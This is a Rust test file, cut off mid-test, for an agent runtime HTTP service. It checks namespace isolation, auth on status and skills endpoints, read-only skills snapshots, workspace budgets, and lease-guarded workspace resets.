include!("runtime_env_http_tests.rs");
use super::*;
use crate::{
    bash::{run_bash, shell_exec_target},
    identity::{RuntimeIdentity, command_jail_root},
    runtime_security::RuntimeFetchSecurity,
    scan::TRUNCATION_MARKER,
    workspace_fs::namespace_workspace,
};
use axum::{
    body::{Body, to_bytes},
    http::{Request, header},
};
use serde_json::json;
use std::path::Path;
use tempfile::tempdir;
use tokio::{fs, time::timeout};
use tower::ServiceExt;

fn request_with_json(path: &str, body: serde_json::Value) -> Request<Body> {
    Request::builder()
        .method("POST")
        .uri(path)
        .header("content-type", "application/json")
        .body(Body::from(body.to_string()))
        .unwrap()
}

fn command_jail_path_under_test(root: &Path, common: &CommonRequest, command_id: &str) -> PathBuf {
    let identity = RuntimeIdentity::from_common(common).expect("test identity must be valid");
    command_jail_root(root, &identity, command_id)
}

fn test_state() -> AppState {
    let root = tempdir().unwrap().keep();
    let skills = tempdir().unwrap().keep();
    let workspace_budget = WorkspaceBudget::new(&root, 64 * 1024 * 1024).unwrap();
    let fetch_security = RuntimeFetchSecurity::new(
        root.join("fetch.sock"),
        b"a sufficiently long runtime unit test key",
        crate::config::FetchClaimLimits {
            protocol_version: crate::fetch_protocol::FETCH_PROTOCOL_VERSION,
            policy_version: "policy-v1".to_string(),
            max_concurrency: 2,
            max_requests: 20,
            max_request_bytes: 8 * 1024 * 1024,
            max_response_bytes: 32 * 1024 * 1024,
        },
    )
    .unwrap();
    let fetch_proxy = RuntimeFetchProxy::enabled(fetch_security, workspace_budget.clone());
    let command_supervisor = CommandSupervisor::test_direct();
    let bash_health = command_supervisor.health();
    crate::sandbox::harden_runtime_supervisor().unwrap();
    AppState {
        workspace_root: root,
        skills_root: Some(skills),
        skill_snapshot: skills::FrozenSkillSnapshot::empty().unwrap(),
        auth_token: None,
        max_output_chars: 128,
        command_timeout: Duration::from_secs(5),
        trace_sink: JsonlTraceSink::new(tempdir().unwrap().keep().join("trace.jsonl")),
        bash_sandbox: BashSandboxMode::None,
        command_supervisor: Some(command_supervisor),
        bash_health,
        fetch_proxy,
        require_fetch_for_readiness: false,
        bash_readiness_error: String::new(),
        workspace_budget,
        namespace_gate: NamespaceGate::default(),
        namespace_use_test_hooks: namespace_gate::NamespaceUseTestHooks::default(),
    }
}

fn get_request(path: &str) -> Request<Body> {
    Request::builder()
        .method("GET")
        .uri(path)
        .body(Body::empty())
        .unwrap()
}

fn common(namespace: &str, run_id: &str) -> CommonRequest {
    CommonRequest {
        namespace: namespace.to_string(),
        run_id: run_id.to_string(),
        cwd: "/workspace".to_string(),
    }
}

fn test_workspace(state: &AppState, namespace: &str) -> PathBuf {
    namespace_workspace(state, &crate::identity::namespace_storage_key(namespace))
}

fn valid_identity(common: &CommonRequest) -> RuntimeIdentity {
    RuntimeIdentity::from_common(common).expect("test identity must be valid")
}

async fn run_bash_for_test(
    state: &AppState,
    req: &BashRequest,
) -> Result<BashResponse, RuntimeError> {
    let identity = valid_identity(&req.common);
    let use_lease = state
        .namespace_gate
        .acquire_use(identity.namespace_key())
        .await
        .unwrap();
    run_bash(state, req, &identity, use_lease).await
}

#[cfg(target_os = "linux")]
async fn assert_background_process_exits(pid_file: &Path) {
    let pid = std::fs::read_to_string(pid_file)
        .expect("background command should write its pid")
        .trim()
        .parse::<u32>()
        .expect("background pid should be numeric");
    let process_path = PathBuf::from(format!("/proc/{pid}"));
    for _ in 0..40 {
        if !process_path.exists() || process_is_zombie(&process_path) {
            return;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("background process {pid} still exists after command cleanup");
}

#[cfg(target_os = "linux")]
fn process_is_zombie(process_path: &Path) -> bool {
    std::fs::read_to_string(process_path.join("status"))
        .ok()
        .and_then(|status| {
            status
                .lines()
                .find(|line| line.starts_with("State:"))
                .and_then(|line| line.split_whitespace().nth(1))
                .map(|state| state == "Z")
        })
        .unwrap_or(false)
}

#[cfg(target_os = "linux")]
async fn kill_test_process_from_pid_file(pid_file: &Path) {
    let pid = std::fs::read_to_string(pid_file)
        .expect("escaped command should write its pid")
        .trim()
        .parse::<libc::pid_t>()
        .expect("escaped pid should be numeric");
    unsafe {
        libc::kill(pid, libc::SIGKILL);
    }
    let process_path = PathBuf::from(format!("/proc/{pid}"));
    for _ in 0..40 {
        if !process_path.exists() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("test cleanup could not kill escaped process {pid}");
}

#[cfg(unix)]
fn create_dir_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::unix::fs::symlink(target, link)
}

#[cfg(windows)]
fn create_dir_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::windows::fs::symlink_dir(target, link)
}

#[cfg(unix)]
fn create_file_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::unix::fs::symlink(target, link)
}

#[cfg(windows)]
fn create_file_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::windows::fs::symlink_file(target, link)
}

#[test]
fn caller_run_id_never_selects_the_jail_path() {
    let first = common("namespace", "caller-a");
    let second = common("namespace", "caller-b");
    let root = Path::new("/runtime/workspaces");

    assert_eq!(
        command_jail_path_under_test(root, &first, "cmd-1"),
        command_jail_path_under_test(root, &second, "cmd-1")
    );
    assert_ne!(
        command_jail_path_under_test(root, &first, "cmd-1"),
        command_jail_path_under_test(root, &first, "cmd-2")
    );
}

#[tokio::test]
async fn runtime_identity_rejects_empty_and_oversize_values_before_path_use() {
    let state = test_state();
    let workspace_root = state.workspace_root.clone();
    let before = std::fs::read_dir(&workspace_root)
        .unwrap()
        .map(|entry| entry.unwrap().file_name())
        .collect::<Vec<_>>();
    let app = app(state);

    for (namespace, run_id) in [
        ("   ".to_string(), "run".to_string()),
        ("namespace".to_string(), "\t".to_string()),
        ("n".repeat(257), "run".to_string()),
        ("namespace".to_string(), "r".repeat(129)),
    ] {
        let response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/write",
                json!({
                    "namespace": namespace,
                    "run_id": run_id,
                    "path": "/workspace/should-not-exist.txt",
                    "content": "side effect",
                }),
            ))
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::BAD_REQUEST);
        let after = std::fs::read_dir(&workspace_root)
            .unwrap()
            .map(|entry| entry.unwrap().file_name())
            .collect::<Vec<_>>();
        assert_eq!(after, before);
    }
}

#[tokio::test]
async fn path_significant_namespaces_use_distinct_storage_directories() {
    let state = test_state();
    let workspace_root = state.workspace_root.clone();
    let app = app(state);

    for (namespace, content) in [("a:b", "first"), ("a/b", "second")] {
        let response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/write",
                json!({
                    "namespace": namespace,
                    "run_id": "run",
                    "path": "/workspace/note.txt",
                    "content": content,
                }),
            ))
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::OK);
    }

    let directories = std::fs::read_dir(workspace_root)
        .unwrap()
        .filter_map(Result::ok)
        .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_dir()))
        .map(|entry| entry.path())
        .collect::<Vec<_>>();
    assert_eq!(directories.len(), 2);
    assert!(
        directories
            .iter()
            .all(|directory| directory.join("note.txt").is_file())
    );
}

#[tokio::test]
async fn read_bounds_workspace_and_skills_text_at_utf8_boundary() {
    let mut state = test_state();
    state.max_output_chars = 4;
    let workspace = test_workspace(&state, "bounded-read");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(workspace.join("large.txt"), "你".repeat(16))
        .await
        .unwrap();
    fs::write(
        state.skills_root.as_ref().unwrap().join("large.txt"),
        "你".repeat(16),
    )
    .await
    .unwrap();
    let app = app(state);

    for path in ["/workspace/large.txt", "/skills/large.txt"] {
        let response = app
            .clone()
            .oneshot(request_with_json(
                "/v1/read",
                json!({
                    "namespace": "bounded-read",
                    "run_id": "read",
                    "path": path,
                }),
            ))
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::OK, "{path}");
        let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
        let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
        assert!(parsed.truncated, "{path}");
        assert_eq!(parsed.content, format!("你{TRUNCATION_MARKER}"), "{path}");
        assert_eq!(
            parsed.content.matches(TRUNCATION_MARKER).count(),
            1,
            "{path}"
        );
    }
}

#[tokio::test]
async fn write_read_and_grep_are_namespace_isolated() {
    let state = test_state();
    let app = app(state);

    let write_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/notes/deep/a.txt",
                "content": "alpha\nbeta\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(write_resp.status(), StatusCode::OK);

    let read_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/notes/deep/a.txt",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(read_resp.status(), StatusCode::OK);
    let body = to_bytes(read_resp.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.content.contains("alpha"));

    let grep_resp = app
        .oneshot(request_with_json(
            "/v1/grep",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "pattern": "beta",
                "path": "/workspace",
            }),
        ))
        .await
        .unwrap();
    let body = to_bytes(grep_resp.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.output.contains("/workspace/notes/deep/a.txt:2:beta"));
    assert!(!parsed.output.contains("workspaces"));
}

#[tokio::test]
async fn status_requires_auth_when_configured() {
    let mut state = test_state();
    state.auth_token = Some(SecretString::new("secret"));
    let app = app(state);

    let denied = app
        .clone()
        .oneshot(get_request("/v1/status"))
        .await
        .unwrap();
    assert_eq!(denied.status(), StatusCode::FORBIDDEN);

    let denied_with_query = app
        .clone()
        .oneshot(get_request("/v1/skills?refresh=true"))
        .await
        .unwrap();
    assert_eq!(denied_with_query.status(), StatusCode::FORBIDDEN);

    let allowed = app
        .oneshot(
            Request::builder()
                .method("GET")
                .uri("/v1/status")
                .header("authorization", "Bearer secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(allowed.status(), StatusCode::OK);
}

#[tokio::test]
async fn skills_snapshot_requires_existing_runtime_auth() {
    let mut state = test_state();
    state.auth_token = Some(SecretString::new("secret"));
    let expected = state.skill_snapshot.json_bytes();
    let app = app(state);

    let denied = app
        .clone()
        .oneshot(get_request("/v1/skills"))
        .await
        .unwrap();
    assert_eq!(denied.status(), StatusCode::FORBIDDEN);

    let allowed = app
        .oneshot(
            Request::builder()
                .method("GET")
                .uri("/v1/skills")
                .header("authorization", "Bearer secret")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(allowed.status(), StatusCode::OK);
    assert_eq!(
        to_bytes(allowed.into_body(), usize::MAX).await.unwrap(),
        expected
    );
}

#[tokio::test]
async fn skills_snapshot_returns_complete_sorted_startup_body_within_bound() {
    let mut state = test_state();
    let skills_root = state.skills_root.as_ref().unwrap();
    fs::create_dir_all(skills_root.join("zeta")).await.unwrap();
    fs::write(
        skills_root.join("zeta/SKILL.md"),
        b"# Zeta\nZeta skill content.\n",
    )
    .await
    .unwrap();
    fs::create_dir_all(skills_root.join("alpha")).await.unwrap();
    fs::write(
        skills_root.join("alpha/SKILL.md"),
        b"# Alpha\nAlpha skill content.\n",
    )
    .await
    .unwrap();
    state.skill_snapshot = skills::FrozenSkillSnapshot::load(state.skills_root.as_deref()).unwrap();
    let expected = state.skill_snapshot.json_bytes();
    let app = app(state);

    let first = app
        .clone()
        .oneshot(get_request("/v1/skills"))
        .await
        .unwrap();
    assert_eq!(first.status(), StatusCode::OK);
    assert_eq!(
        first.headers().get("content-type").unwrap(),
        "application/json"
    );
    let first_body = to_bytes(first.into_body(), usize::MAX).await.unwrap();
    assert_eq!(first_body, expected);
    assert!(first_body.len() <= skills::MAX_SKILLS_RESPONSE_BYTES);

    let snapshot: skills::SkillSnapshot = serde_json::from_slice(&first_body).unwrap();
    assert_eq!(
        snapshot
            .skills
            .iter()
            .map(|skill| skill.name.as_str())
            .collect::<Vec<_>>(),
        vec!["alpha", "zeta"]
    );
    assert_eq!(
        snapshot.skills[0].content,
        "# Alpha\nAlpha skill content.\n"
    );
    assert_eq!(snapshot.skills[1].content, "# Zeta\nZeta skill content.\n");
    assert_eq!(
        snapshot.skills[0].sha256,
        hex_string(&Sha256::digest(snapshot.skills[0].content.as_bytes()))
    );
    assert_eq!(
        snapshot.skills[1].sha256,
        hex_string(&Sha256::digest(snapshot.skills[1].content.as_bytes()))
    );
    assert_eq!(
        snapshot.snapshot_sha256,
        skills::snapshot_sha256(snapshot.schema_version, &snapshot.skills)
    );

    let second = app.oneshot(get_request("/v1/skills")).await.unwrap();
    assert_eq!(second.status(), StatusCode::OK);
    assert_eq!(
        to_bytes(second.into_body(), usize::MAX).await.unwrap(),
        first_body
    );
}

#[tokio::test]
async fn skills_snapshot_does_not_change_after_live_skills_mutation() {
    let mut state = test_state();
    let skills_root = state.skills_root.as_ref().unwrap();
    fs::create_dir_all(skills_root.join("alpha")).await.unwrap();
    let skill_path = skills_root.join("alpha/SKILL.md");
    fs::write(&skill_path, b"# Alpha\nBefore startup.\n")
        .await
        .unwrap();
    state.skill_snapshot = skills::FrozenSkillSnapshot::load(state.skills_root.as_deref()).unwrap();
    let expected = state.skill_snapshot.json_bytes();
    let app = app(state);

    let before = app
        .clone()
        .oneshot(get_request("/v1/skills"))
        .await
        .unwrap();
    assert_eq!(before.status(), StatusCode::OK);
    assert_eq!(
        to_bytes(before.into_body(), usize::MAX).await.unwrap(),
        expected
    );

    fs::write(&skill_path, b"# Alpha\nAfter startup.\n")
        .await
        .unwrap();

    let after = app.oneshot(get_request("/v1/skills")).await.unwrap();
    assert_eq!(after.status(), StatusCode::OK);
    assert_eq!(
        to_bytes(after.into_body(), usize::MAX).await.unwrap(),
        expected
    );
}

#[tokio::test]
async fn generic_skills_read_remains_live_after_snapshot_freeze() {
    let mut state = test_state();
    let skills_root = state.skills_root.as_ref().unwrap();
    fs::create_dir_all(skills_root.join("alpha")).await.unwrap();
    let skill_path = skills_root.join("alpha/SKILL.md");
    fs::write(&skill_path, b"# Alpha\nBefore startup.\n")
        .await
        .unwrap();
    state.skill_snapshot = skills::FrozenSkillSnapshot::load(state.skills_root.as_deref()).unwrap();
    let app = app(state);

    fs::write(&skill_path, b"# Alpha\nAfter startup.\n")
        .await
        .unwrap();

    let response = app
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "live-skills",
                "run_id": "read",
                "path": "/skills/alpha/SKILL.md",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::OK);
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert_eq!(parsed.content, "# Alpha\nAfter startup.\n");
}

#[tokio::test]
async fn skills_snapshot_rejects_query_refresh_and_filter_parameters() {
    let state = test_state();
    let app = app(state);

    for path in [
        "/v1/skills?refresh=true",
        "/v1/skills?name=alpha",
        "/v1/skills?filter=runtime-global",
    ] {
        let response = app.clone().oneshot(get_request(path)).await.unwrap();
        assert_eq!(response.status(), StatusCode::BAD_REQUEST, "{path}");
        let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
        assert_eq!(
            serde_json::from_slice::<serde_json::Value>(&body).unwrap()["error"],
            "skills snapshot does not accept query parameters",
            "{path}"
        );
    }
}

#[tokio::test]
async fn status_reports_independent_bash_and_fetch_readiness_without_secrets() {
    let mut state = test_state();
    state.require_fetch_for_readiness = true;
    fs::write(state.fetch_proxy.socket_path().unwrap(), b"not a broker")
        .await
        .unwrap();
    let response = app(state).oneshot(get_request("/v1/status")).await.unwrap();
    assert_eq!(response.status(), StatusCode::OK);
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    let status: serde_json::Value = serde_json::from_slice(&body).unwrap();

    assert_eq!(status["ok"], false);
    assert_eq!(status["bash_ready"], true);
    assert_eq!(status["fetch_enabled"], true);
    assert_eq!(status["fetch_ready"], false);
    assert_eq!(status["policy_version"], "policy-v1");
    assert_eq!(status["readiness_error"], "fetch broker unavailable");
    let serialized = String::from_utf8(body.to_vec()).unwrap();
    assert!(!serialized.contains("runtime unit test key"));
    assert!(!serialized.contains("AGENT_FETCH_TOKEN"));
}

#[tokio::test]
async fn optional_fetch_outage_does_not_disable_local_readiness() {
    let state = test_state();
    let response = app(state).oneshot(get_request("/v1/status")).await.unwrap();
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    let status: serde_json::Value = serde_json::from_slice(&body).unwrap();

    assert_eq!(status["ok"], true);
    assert_eq!(status["bash_ready"], true);
    assert_eq!(status["fetch_ready"], false);
    assert_eq!(status["readiness_error"], "");
}

#[tokio::test]
async fn write_and_edit_capacity_failures_preserve_existing_file() {
    let mut write_state = test_state();
    write_state.workspace_budget = WorkspaceBudget::new(&write_state.workspace_root, 4).unwrap();
    let write_app = app(write_state.clone());
    let initial = write_app
        .clone()
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "budget",
                "run_id": "write",
                "path": "/workspace/note.txt",
                "content": "old\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(initial.status(), StatusCode::OK);
    let rejected = write_app
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "budget",
                "run_id": "write",
                "path": "/workspace/note.txt",
                "content": "too large",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(rejected.status(), StatusCode::BAD_REQUEST);
    assert_eq!(
        fs::read_to_string(test_workspace(&write_state, "budget").join("note.txt"))
            .await
            .unwrap(),
        "old\n"
    );

    let edit_app = app(write_state.clone());
    let rejected = edit_app
        .oneshot(request_with_json(
            "/v1/edit",
            json!({
                "namespace": "budget",
                "run_id": "edit",
                "path": "/workspace/note.txt",
                "patch": "@@ -1 +1 @@\n-old\n+expanded\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(rejected.status(), StatusCode::BAD_REQUEST);
    assert_eq!(
        fs::read_to_string(test_workspace(&write_state, "budget").join("note.txt"))
            .await
            .unwrap(),
        "old\n"
    );
}

#[tokio::test]
async fn disabled_skills_root_rejects_generic_skills_access() {
    let mut state = test_state();
    state.skills_root = None;
    let app = app(state);

    for path in ["/v1/read", "/v1/grep"] {
        let body = if path == "/v1/read" {
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/skills/demo/SKILL.md",
            })
        } else {
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "pattern": "Demo",
                "path": "/skills",
            })
        };
        let response = app
            .clone()
            .oneshot(request_with_json(path, body))
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::BAD_REQUEST);
        let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
        assert!(
            String::from_utf8(body.to_vec())
                .unwrap()
                .contains("skills root is disabled")
        );
    }

    let response = app.oneshot(get_request("/v1/status")).await.unwrap();
    assert_eq!(response.status(), StatusCode::OK);
    let body = to_bytes(response.into_body(), usize::MAX).await.unwrap();
    assert_eq!(
        serde_json::from_slice::<serde_json::Value>(&body).unwrap()["skills_root"],
        ""
    );
}

#[tokio::test]
async fn skills_are_readable_but_not_writable() {
    let state = test_state();
    fs::create_dir_all(state.skills_root.as_ref().unwrap().join("demo"))
        .await
        .unwrap();
    fs::write(
        state.skills_root.as_ref().unwrap().join("demo/SKILL.md"),
        b"# Demo\n",
    )
    .await
    .unwrap();
    let app = app(state);

    let read_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/skills/demo/SKILL.md",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(read_resp.status(), StatusCode::OK);
    let body = to_bytes(read_resp.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.content.contains("# Demo"));

    let grep_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/grep",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "pattern": "Demo",
                "path": "/skills",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(grep_resp.status(), StatusCode::OK);
    let body = to_bytes(grep_resp.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.output.contains("/skills/demo/SKILL.md:1:# Demo"));
    assert!(!parsed.output.contains("skills_root"));

    let write_resp = app
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/skills/demo/SKILL.md",
                "content": "changed",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(write_resp.status(), StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn edit_applies_patch_and_skills_stay_read_only() {
    let state = test_state();
    fs::create_dir_all(state.skills_root.as_ref().unwrap().join("demo"))
        .await
        .unwrap();
    fs::write(
        state.skills_root.as_ref().unwrap().join("demo/SKILL.md"),
        b"# Demo\n",
    )
    .await
    .unwrap();
    let app = app(state);

    let write_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/write",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/notes/a.txt",
                "content": "hello\nworld\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(write_resp.status(), StatusCode::OK);

    let edit_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/edit",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/notes/a.txt",
                "patch": "--- a/notes/a.txt\n+++ b/notes/a.txt\n@@ -1,2 +1,2 @@\n hello\n-world\n+agent\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(edit_resp.status(), StatusCode::OK);

    let read_resp = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/workspace/notes/a.txt",
            }),
        ))
        .await
        .unwrap();
    let body = to_bytes(read_resp.into_body(), usize::MAX).await.unwrap();
    let parsed: TextResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.content.contains("hello\nagent"));

    let skill_edit_resp = app
        .oneshot(request_with_json(
            "/v1/edit",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
                "path": "/skills/demo/SKILL.md",
                "patch": "--- a/SKILL.md\n+++ b/SKILL.md\n@@ -1 +1 @@\n-# Demo\n+# Changed\n",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(skill_edit_resp.status(), StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn reset_removes_only_target_namespace() {
    let state = test_state();
    let current = test_workspace(&state, "bot:tg:-1");
    let other = test_workspace(&state, "bot:tg:-2");
    fs::create_dir_all(&current).await.unwrap();
    fs::create_dir_all(&other).await.unwrap();
    fs::write(current.join("note.txt"), b"delete me")
        .await
        .unwrap();
    fs::write(other.join("note.txt"), b"keep me").await.unwrap();
    let app = app(state);

    let resp = app
        .oneshot(request_with_json(
            "/v1/reset",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_test",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body = to_bytes(resp.into_body(), usize::MAX).await.unwrap();
    let parsed: ResetResponse = serde_json::from_slice(&body).unwrap();
    assert!(parsed.ok);
    assert!(parsed.removed);
    assert!(!current.exists());
    assert!(other.join("note.txt").exists());
}

#[tokio::test]
async fn namespace_use_leases_block_reset_without_deleting_workspace() {
    use namespace_gate::{Operation, Phase};

    for (operation, path, body) in [
        (
            Operation::Read,
            "/v1/read",
            json!({
                "namespace": "gate",
                "run_id": "read",
                "path": "/workspace/source.txt",
            }),
        ),
        (
            Operation::Grep,
            "/v1/grep",
            json!({
                "namespace": "gate",
                "run_id": "grep",
                "pattern": "needle",
                "path": "/workspace",
            }),
        ),
        (
            Operation::Write,
            "/v1/write",
            json!({
                "namespace": "gate",
                "run_id": "write",
                "path": "/workspace/written.txt",
                "content": "written\n",
            }),
        ),
        (
            Operation::Edit,
            "/v1/edit",
            json!({
                "namespace": "gate",
                "run_id": "edit",
                "path": "/workspace/source.txt",
                "patch": "@@ -1,2 +1,2 @@\n needle\n-before\n+after\n",
            }),
        ),
    ] {
        let state = test_state();
        let workspace = test_workspace(&state, "gate");
        fs::create_dir_all(&workspace).await.unwrap();
        fs::write(workspace.join("source.txt"), b"needle\nbefore\n")
            .await
            .unwrap();
        fs::write(workspace.join("sentinel.txt"), b"do not delete")
            .await
            .unwrap();
        let hooks = state.namespace_use_test_hooks.clone();
        let mut hook = hooks.arm(operation, Phase::LeaseAcquired);
        let app = app(state);
        let operation_app = app.clone();
        let operation_task = tokio::spawn(async move {
            operation_app
                .oneshot(request_with_json(path, body))
                .await
                .unwrap()
        });

        hook.wait_until_reached().await;
        let busy_reset = app
            .clone()
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": "gate", "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(
            (
                busy_reset.status(),
                workspace.join("sentinel.txt").is_file(),
            ),
            (StatusCode::CONFLICT, true),
            "{operation:?}"
        );

        hook.release();
        assert_eq!(operation_task.await.unwrap().status(), StatusCode::OK);
        let reset = app
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": "gate", "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(reset.status(), StatusCode::OK, "{operation:?}");
        assert!(!workspace.exists(), "{operation:?}");
    }
}

#[tokio::test]
async fn cancelled_blocking_read_worker_keeps_namespace_busy_until_it_exits() {
    let state = test_state();
    let workspace = test_workspace(&state, "cancel-gate");
    fs::create_dir_all(&workspace).await.unwrap();
    fs::write(workspace.join("sentinel.txt"), b"do not delete")
        .await
        .unwrap();
    let gate = state.namespace_gate.clone();
    let namespace_key = crate::identity::namespace_storage_key("cancel-gate");
    let use_lease = gate.acquire_use(&namespace_key).await.unwrap();
    let (started_tx, started_rx) = std::sync::mpsc::sync_channel(1);
    let (cancelled_tx, cancelled_rx) = tokio::sync::oneshot::channel();
    let (permit_exit_tx, permit_exit_rx) = std::sync::mpsc::sync_channel(1);
    let (exited_tx, exited_rx) = tokio::sync::oneshot::channel();
    let worker = scan::spawn_cancellable_blocking(move |cancel| {
        let use_lease = use_lease;
        started_tx.send(()).unwrap();
        while !cancel.load(std::sync::atomic::Ordering::Acquire) {
            std::thread::yield_now();
        }
        cancelled_tx.send(()).unwrap();
        permit_exit_rx.recv().unwrap();
        drop(use_lease);
        exited_tx.send(()).unwrap();
    });
    tokio::task::spawn_blocking(move || started_rx.recv().unwrap())
        .await
        .unwrap();
    let app = app(state);

    drop(worker);
    cancelled_rx.await.unwrap();
    let busy_reset = app
        .clone()
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "cancel-gate", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(busy_reset.status(), StatusCode::CONFLICT);
    assert!(workspace.join("sentinel.txt").is_file());

    permit_exit_tx.send(()).unwrap();
    exited_rx.await.unwrap();
    let reset = app
        .oneshot(request_with_json(
            "/v1/reset",
            json!({ "namespace": "cancel-gate", "run_id": "reset" }),
        ))
        .await
        .unwrap();
    assert_eq!(reset.status(), StatusCode::OK);
    assert!(!workspace.exists());
}

#[tokio::test]
async fn cancelled_write_and_edit_workers_keep_namespace_busy_until_they_release_it() {
    use namespace_gate::{Operation, Phase};

    for (operation, path, body) in [
        (
            Operation::Write,
            "/v1/write",
            json!({
                "namespace": "cancel-write",
                "run_id": "write",
                "path": "/workspace/note.txt",
                "content": "written\n",
            }),
        ),
        (
            Operation::Edit,
            "/v1/edit",
            json!({
                "namespace": "cancel-edit",
                "run_id": "edit",
                "path": "/workspace/note.txt",
                "patch": "@@ -1 +1 @@\n-before\n+after\n",
            }),
        ),
    ] {
        let state = test_state();
        let namespace = match operation {
            Operation::Write => "cancel-write",
            Operation::Edit => "cancel-edit",
            _ => unreachable!(),
        };
        let workspace = test_workspace(&state, namespace);
        fs::create_dir_all(&workspace).await.unwrap();
        fs::write(workspace.join("note.txt"), b"before\n")
            .await
            .unwrap();
        fs::write(workspace.join("sentinel.txt"), b"do not delete")
            .await
            .unwrap();
        let hooks = state.namespace_use_test_hooks.clone();
        let mut worker_started = hooks.arm(operation, Phase::BlockingWorkerStarted);
        let mut worker_completed = hooks.arm(operation, Phase::WorkerCompleted);
        let app = app(state);
        let request_app = app.clone();
        let request = tokio::spawn(async move {
            request_app
                .oneshot(request_with_json(path, body))
                .await
                .unwrap()
        });

        worker_started.wait_until_reached().await;
        request.abort();
        assert!(request.await.unwrap_err().is_cancelled());
        let busy_reset = app
            .clone()
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": namespace, "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(
            (
                busy_reset.status(),
                workspace.join("sentinel.txt").is_file(),
            ),
            (StatusCode::CONFLICT, true),
            "{operation:?}"
        );

        worker_started.release();
        worker_completed.wait_until_reached().await;
        let reset = app
            .clone()
            .oneshot(request_with_json(
                "/v1/reset",
                json!({ "namespace": namespace, "run_id": "reset" }),
            ))
            .await
            .unwrap();
        assert_eq!(reset.status(), StatusCode::OK, "{operation:?}");
        assert!(!workspace.exists(), "{operation:?}");
        worker_completed.release();
    }
}

#[tokio::test]
async fn cancelled_write_and_edit_reservations_keep_namespace_busy_until_they_release_it() {
    use namespace_gate::{Operation, Phase};

    for (operation, path, body) in [
        (
            Operation::Write,
            "/v1/write",
            json!({
